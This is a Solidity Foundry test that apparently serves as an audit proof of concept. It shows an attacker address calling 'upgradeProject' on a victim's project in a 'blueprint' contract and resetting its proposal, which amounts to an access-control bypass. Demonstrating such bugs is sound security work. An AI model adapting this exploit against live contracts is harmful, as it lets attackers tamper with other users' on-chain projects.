// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_219_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xBAD);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        bytes32 pid = keccak256("victim-project-1");
        vm.prank(victim);
        bytes32 reqId = blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server");
        require(reqId != bytes32(0), "setup failed");

        (, bytes32 propBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(propBefore != bytes32(0), "proposal not set");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("attackerUpgradesVictimProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 propAfter,) = blueprint.getProjectInfo(pid);
        assertEq(propAfter, bytes32(0), "proposal not reset");
    }
}
